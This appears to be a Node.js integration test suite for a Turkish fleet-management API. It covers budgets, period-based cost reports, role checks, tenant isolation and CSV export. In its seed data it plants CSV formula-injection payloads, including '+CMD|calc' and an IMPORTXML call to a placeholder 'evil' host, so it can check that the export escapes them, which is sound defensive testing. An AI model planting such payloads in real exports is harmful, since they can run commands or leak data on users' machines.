const { describe, it, before, after } = require('node:test');
const assert = require('node:assert/strict');
const { runMigrations } = require('../scripts/migrate');
const { bugunTR, gunEkleTR } = require('../utils/dateUtils');
const { resetAllRateLimiters, stopAllRateLimiterCleanups } = require('../middlewares/rateLimiter');
const {
  pool, startTestServer, requestJson, createTestOrg, createTestUser,
  loginUser, takeExternalSnapshot, cleanupTestSuite,
} = require('./helpers/pgTestHarness');

const fetchCsv = async (baseUrl, reqPath, token) => {
  const res = await fetch(`${baseUrl}${reqPath}`, {
    headers: token ? { Authorization: `Bearer ${token}` } : {},
  });
  const buf = Buffer.from(await res.arrayBuffer());
  return { status: res.status, headers: res.headers, buf, text: buf.toString('utf8') };
};

describe('EVRE 2 — PAKET 7 (E2-P7): Kurumsal Bütçe, Dönemli SQL NUMERIC TCO (KM/SMH Ayrı) ve OWASP CSV İhracı', () => {
  let srv, beforeSnap;
  let orgA, orgB, adminA, fmFinA, fmNoFinA, drvA, adminB;
  let tokAdminA, tokFmFinA, tokFmNoFinA, tokDrvA, tokAdminB;
  let kmVehA, smhVehA, archVehA, vehB;
  let today, wStart, dOld;

  before(async () => {
    await runMigrations(pool);
    await cleanupTestSuite();
    beforeSnap = await takeExternalSnapshot();
    srv = await startTestServer();

    today = bugunTR();
    wStart = gunEkleTR(today, -10);
    dOld = gunEkleTR(today, -75);

    orgA = await createTestOrg('e2p7A');
    orgB = await createTestOrg('e2p7B');

    adminA = await createTestUser({ orgId: orgA.org_id, role: 'SYSTEM_ADMIN', tag: 'p7AdmA' });
    fmFinA = await createTestUser({
      orgId: orgA.org_id, role: 'FLEET_MANAGER', tag: 'p7FmFin',
      yetkiler: { yakit: true, bakim: true, finans: true, zimmet: true, envanter: true, ekip: true },
    });
    fmNoFinA = await createTestUser({
      orgId: orgA.org_id, role: 'FLEET_MANAGER', tag: 'p7FmNoFin',
      yetkiler: { yakit: true, bakim: true, finans: false, zimmet: true, envanter: true, ekip: true },
    });
    drvA = await createTestUser({ orgId: orgA.org_id, role: 'DRIVER', tag: 'p7DrvA', yetkiler: { yakit: true } });
    adminB = await createTestUser({ orgId: orgB.org_id, role: 'SYSTEM_ADMIN', tag: 'p7AdmB' });

    tokAdminA = (await loginUser(srv.baseUrl, adminA.email)).body.token;
    tokFmFinA = (await loginUser(srv.baseUrl, fmFinA.email)).body.token;
    tokFmNoFinA = (await loginUser(srv.baseUrl, fmNoFinA.email)).body.token;
    tokDrvA = (await loginUser(srv.baseUrl, drvA.email)).body.token;
    tokAdminB = (await loginUser(srv.baseUrl, adminB.email)).body.token;

    const rKm = await requestJson(srv.baseUrl, '/api/araclar/ekle', {
      method: 'POST', token: tokAdminA,
      body: { plaka: '34 P7 101', kategori: 'Çekici', marka: 'Mercedes-Benz', model: 'Actros', yil: 2024, guncel_km: 48000, sayac_tipi: 'KM' },
    });
    const rSmh = await requestJson(srv.baseUrl, '/api/araclar/ekle', {
      method: 'POST', token: tokAdminA,
      body: { plaka: '06 P7 601', kategori: 'İş Makinesi', marka: 'CAT', model: '336', yil: 2024, guncel_calisma_saati: 1150, sayac_tipi: 'SMH' },
    });
    const rArch = await requestJson(srv.baseUrl, '/api/araclar/ekle', {
      method: 'POST', token: tokAdminA,
      body: { plaka: '34 P7 999', kategori: 'Kamyon', marka: 'MAN', model: 'TGX', yil: 2021, guncel_km: 80000, sayac_tipi: 'KM' },
    });
    const rVehB = await requestJson(srv.baseUrl, '/api/araclar/ekle', {
      method: 'POST', token: tokAdminB,
      body: { plaka: '16 P7 801', kategori: 'Çekici', marka: 'Volvo', model: 'FH', yil: 2024, guncel_km: 30000, sayac_tipi: 'KM' },
    });
    kmVehA = rKm.body.arac.arac_id;
    smhVehA = rSmh.body.arac.arac_id;
    archVehA = rArch.body.arac.arac_id;
    vehB = rVehB.body.arac.arac_id;

    // Dönem dışı eski kayıtlar (dOld = -75g)
    await requestJson(srv.baseUrl, '/api/yakitlar', { method: 'POST', token: tokAdminA, body: { arac_id: kmVehA, tarih: dOld, litre: 200, tutar: 9000, km: 49000 } });
    await requestJson(srv.baseUrl, '/api/yakitlar', { method: 'POST', token: tokAdminA, body: { arac_id: smhVehA, tarih: dOld, litre: 90, tutar: 4500, km: 1180 } });

    // Dar dönem [wStart..today] KM aracı: yakit 10.000 + bakim 5.000 = 15.000 ₺, delta 1000 KM -> 15.00 ₺/KM
    await requestJson(srv.baseUrl, '/api/yakitlar', {
      method: 'POST', token: tokAdminA,
      body: { arac_id: kmVehA, tarih: wStart, litre: 100, tutar: 4000, km: 50200, notlar: '  =SUM(A1:A2)' },
    });
    await requestJson(srv.baseUrl, '/api/yakitlar', {
      method: 'POST', token: tokAdminA,
      body: { arac_id: kmVehA, tarih: today, litre: 150, tutar: 6000, km: 51200, fatura_no: '+CMD|calc' },
    });
    await requestJson(srv.baseUrl, '/api/bakimlar', {
      method: 'POST', token: tokAdminA,
      body: { arac_id: kmVehA, bakim_tipi: 'Periyodik Bakım', tarih: today, km: 51200, maliyet: 5000, notlar: '-10+20' },
    });

    // Dar dönem [wStart..today] SMH aracı: yakit 8.000 ₺, delta 20 Saat -> 400.00 ₺/Saat
    await requestJson(srv.baseUrl, '/api/yakitlar', { method: 'POST', token: tokAdminA, body: { arac_id: smhVehA, tarih: wStart, litre: 75, tutar: 3000, km: 1210 } });
    await requestJson(srv.baseUrl, '/api/yakitlar', { method: 'POST', token: tokAdminA, body: { arac_id: smhVehA, tarih: today, litre: 125, tutar: 5000, km: 1230 } });

    // Arşivlenecek araç: dar dönem içinde 12.000 ₺ bakım -> ardından arşiv
    await requestJson(srv.baseUrl, '/api/bakimlar', { method: 'POST', token: tokAdminA, body: { arac_id: archVehA, bakim_tipi: 'Ağır Revizyon', tarih: wStart, km: 80500, maliyet: 12000 } });
    await requestJson(srv.baseUrl, `/api/araclar/${archVehA}/arsiv`, { method: 'PATCH', token: tokAdminA, body: { arsiv_nedeni: 'E2P7 arşiv testi' } });

    // OWASP iş emri + ORG-B izolasyon verileri
    await pool.query(
      `INSERT INTO is_emirleri (org_id, arac_id, baslik, servis_adi, red_iptal_nedeni, kategori, durum)
       VALUES ($1, $2, '@IMPORTXML("http://evil")', '  +CMD|calc', E'\\tAtölyeA', 'ariza', 'acik')`,
      [orgA.org_id, kmVehA]
    );
    await requestJson(srv.baseUrl, '/api/yakitlar', { method: 'POST', token: tokAdminB, body: { arac_id: vehB, tarih: today, litre: 80, tutar: 3600, km: 30500, notlar: 'ORG-B Yakıt' } });
    await requestJson(srv.baseUrl, '/api/is-emirleri', { method: 'POST', token: tokAdminB, body: { arac_id: vehB, baslik: 'ORG-B Gizli İş Emri', kategori: 'ariza' } });
  });

  after(async () => {
    resetAllRateLimiters();
    stopAllRateLimiterCleanups();
    if (srv) await srv.close();
    await cleanupTestSuite();
    const afterSnap = await takeExternalSnapshot();
    await pool.end();
    assert.deepEqual(afterSnap, beforeSnap);
  });

  it('1) ADD-17: GET/PUT /api/raporlar/butce yaşam döngüsü, 422 INVALID_BUDGET_AMOUNT, 0-bütçe güvenliği, 403 RBAC, kiracı duvarı ve BUTCE_GUNCELLENDI denetim izi', async () => {
    for (const tok of [tokDrvA, tokFmNoFinA]) {
      assert.equal((await requestJson(srv.baseUrl, '/api/raporlar/butce', { token: tok })).status, 403);
      assert.equal((await requestJson(srv.baseUrl, '/api/raporlar/butce', {
        method: 'PUT', token: tok, body: { aylik_yakit_butcesi: 10000, aylik_bakim_butcesi: 5000 },
      })).status, 403);
    }

    for (const badBody of [
      { aylik_yakit_butcesi: -500, aylik_bakim_butcesi: 10000 },
      { aylik_yakit_butcesi: 10000, aylik_bakim_butcesi: 'gecersiz_sayi' },
      { aylik_yakit_butcesi: null, aylik_bakim_butcesi: 5000 },
    ]) {
      const r = await requestJson(srv.baseUrl, '/api/raporlar/butce', { method: 'PUT', token: tokAdminA, body: badBody });
      assert.equal(r.status, 422);
      assert.equal(r.body.code, 'INVALID_BUDGET_AMOUNT');
    }

    // 0 bütçe -> 0 bölme hatasız, Number.isFinite güvenli
    const zeroPut = await requestJson(srv.baseUrl, '/api/raporlar/butce', {
      method: 'PUT', token: tokAdminA, body: { aylik_yakit_butcesi: 0, aylik_bakim_butcesi: 0 },
    });
    assert.equal(zeroPut.status, 200);
    assert.equal(zeroPut.body.butce.toplam_butce, 0);
    assert.equal(zeroPut.body.butce.tanimli_mi, false);
    assert.equal(Number.isFinite(zeroPut.body.mevcut_ay.kullanim_yuzdesi), true);
    assert.equal(zeroPut.body.mevcut_ay.kullanim_yuzdesi, 0);

    // Gerçek bütçe güncellemesi + cari ay SQL NUMERIC gerçekleşen + ORG-B izolasyonu + denetim izi
    const orgBBefore = await requestJson(srv.baseUrl, '/api/raporlar/butce', { token: tokAdminB });
    const putOk = await requestJson(srv.baseUrl, '/api/raporlar/butce', {
      method: 'PUT', token: tokFmFinA, body: { aylik_yakit_butcesi: 80000, aylik_bakim_butcesi: 20000 },
    });
    assert.equal(putOk.status, 200);
    assert.equal(putOk.body.butce.toplam_butce, 100000);
    assert.ok(Number(putOk.body.mevcut_ay.toplam_gerceklesen) >= 16000);
    assert.ok(Number(putOk.body.mevcut_ay.kullanim_yuzdesi) > 0);

    const orgBAfter = await requestJson(srv.baseUrl, '/api/raporlar/butce', { token: tokAdminB });
    assert.equal(orgBAfter.body.butce.toplam_butce, orgBBefore.body.butce.toplam_butce);

    const aud = await pool.query(
      `SELECT org_id, varlik_id, detay_json FROM denetim_kayitlari WHERE org_id = $1 AND eylem = 'BUTCE_GUNCELLENDI' ORDER BY denetim_id DESC LIMIT 1`,
      [orgA.org_id]
    );
    assert.equal(aud.rowCount, 1);
    assert.equal(aud.rows[0].org_id, orgA.org_id);
    assert.equal(aud.rows[0].varlik_id, orgA.org_id);
    assert.equal(Number(aud.rows[0].detay_json.toplam_butce), 100000);
  });

  it('2) ADD-18 (OPUS-01): 4 rapor ucunda baslangic/bitis + arsiv_dahil eşitliği, ayrı KM (15 ₺/KM) ve SMH (400 ₺/Saat) SQL NUMERIC havuzu ve 422 tarih kilidi', async () => {
    const qBase = `baslangic=${wStart}&bitis=${today}`;
    const [tcoAct, tcoArc, ozAct, ozArc, trAct, trArc, arAct, arArc] = await Promise.all([
      requestJson(srv.baseUrl, `/api/raporlar/tco-analizi?${qBase}&arsiv_dahil=false`, { token: tokFmFinA }),
      requestJson(srv.baseUrl, `/api/raporlar/tco-analizi?${qBase}&arsiv_dahil=true`, { token: tokFmFinA }),
      requestJson(srv.baseUrl, `/api/raporlar/genel-ozet?${qBase}&arsiv_dahil=false`, { token: tokFmFinA }),
      requestJson(srv.baseUrl, `/api/raporlar/genel-ozet?${qBase}&arsiv_dahil=true`, { token: tokFmFinA }),
      requestJson(srv.baseUrl, `/api/raporlar/aylik-trend?${qBase}&arsiv_dahil=false`, { token: tokFmFinA }),
      requestJson(srv.baseUrl, `/api/raporlar/aylik-trend?${qBase}&arsiv_dahil=true`, { token: tokFmFinA }),
      requestJson(srv.baseUrl, `/api/raporlar/arac-maliyet?${qBase}&arsiv_dahil=false`, { token: tokFmFinA }),
      requestJson(srv.baseUrl, `/api/raporlar/arac-maliyet?${qBase}&arsiv_dahil=true`, { token: tokFmFinA }),
    ]);

    // Dönem dışı (-75g: 9000+4500) dışarıda kalır; aktif toplam = 15000 + 8000 = 23000, arşiv dahil = 35000
    assert.equal(Number(tcoAct.body.ozet.toplam_filo_maliyet), 23000);
    assert.equal(Number(tcoArc.body.ozet.toplam_filo_maliyet), 35000);
    assert.equal(Number(ozAct.body.toplam_gider), 23000);
    assert.equal(Number(ozArc.body.toplam_gider), 35000);
    assert.equal(trAct.body.reduce((s, r) => s + Number(r.toplam_harcama), 0), 23000);
    assert.equal(trArc.body.reduce((s, r) => s + Number(r.toplam_harcama), 0), 35000);
    assert.equal(arAct.body.reduce((s, r) => s + Number(r.toplam_maliyet), 0), 23000);
    assert.equal(arArc.body.reduce((s, r) => s + Number(r.toplam_maliyet), 0), 35000);

    // KM (15000 / 1000 = 15 ₺/KM) ve SMH (8000 / 20 = 400 ₺/Saat) kesinlikle karışmaz
    assert.equal(Number(tcoAct.body.ozet.km_havuzu.birim_maliyet), 15);
    assert.equal(Number(tcoAct.body.ozet.smh_havuzu.birim_maliyet), 400);
    assert.equal(Number(ozAct.body.km_havuzu.birim_maliyet), 15);
    assert.equal(Number(ozAct.body.smh_havuzu.birim_maliyet), 400);

    const kmRow = arAct.body.find((r) => r.plaka === '34 P7 101');
    const smhRow = arAct.body.find((r) => r.plaka === '06 P7 601');
    assert.equal(Number(kmRow.birim_maliyet), 15);
    assert.equal(kmRow.birim_etiket, '₺/KM');
    assert.equal(Number(smhRow.birim_maliyet), 400);
    assert.equal(smhRow.birim_etiket, '₺/Saat');

    for (const ep of ['tco-analizi', 'genel-ozet', 'aylik-trend', 'arac-maliyet']) {
      const rev = await requestJson(srv.baseUrl, `/api/raporlar/${ep}?baslangic=2026-10-20&bitis=2026-10-05`, { token: tokFmFinA });
      assert.equal(rev.status, 422, `${ep} ters tarihte 422 dönmeli`);
      assert.equal(rev.body.code, 'INVALID_DATE_RANGE');
    }
  });

  it('3) ADD-19: filo-maliyet, hareketler ve is-emirleri CSV uçlarında UTF-8 BOM, OWASP formül zırhı ve 0 ORG-B sızıntısı', async () => {
    const [filoCsv, harCsv, woCsv] = await Promise.all([
      fetchCsv(srv.baseUrl, `/api/raporlar/export/filo-maliyet?baslangic=${wStart}&bitis=${today}`, tokFmFinA),
      fetchCsv(srv.baseUrl, `/api/raporlar/export/hareketler?baslangic=${wStart}&bitis=${today}`, tokFmFinA),
      fetchCsv(srv.baseUrl, '/api/raporlar/export/is-emirleri', tokFmFinA),
    ]);

    for (const c of [filoCsv, harCsv, woCsv]) {
      assert.equal(c.status, 200);
      assert.match(String(c.headers.get('content-type')), /^text\/csv;\s*charset=utf-8/i);
      assert.deepEqual([...c.buf.subarray(0, 3)], [0xef, 0xbb, 0xbf]);
      assert.equal(c.text.startsWith('\uFEFF'), true);
      assert.equal(c.text.includes('16 P7 801'), false, 'ORG-B plakası CSV çıktısına sızamaz');
      assert.equal(c.text.includes('ORG-B'), false, 'ORG-B metni CSV çıktısına sızamaz');
    }

    assert.equal(filoCsv.text.includes('34 P7 101') && filoCsv.text.includes('06 P7 601'), true);
    assert.equal(filoCsv.text.includes('34 P7 999'), false);
    assert.equal(harCsv.text.includes("'  =SUM(A1:A2)"), true);
    assert.equal(harCsv.text.includes("'+CMD|calc"), true);
    assert.equal(harCsv.text.includes("'-10+20"), true);
    assert.equal(woCsv.text.includes('"\'@IMPORTXML(""http://evil"")"'), true);
    assert.equal(woCsv.text.includes("'  +CMD|calc"), true);
    assert.equal(woCsv.text.includes("'\tAtölyeA"), true);
  });
});
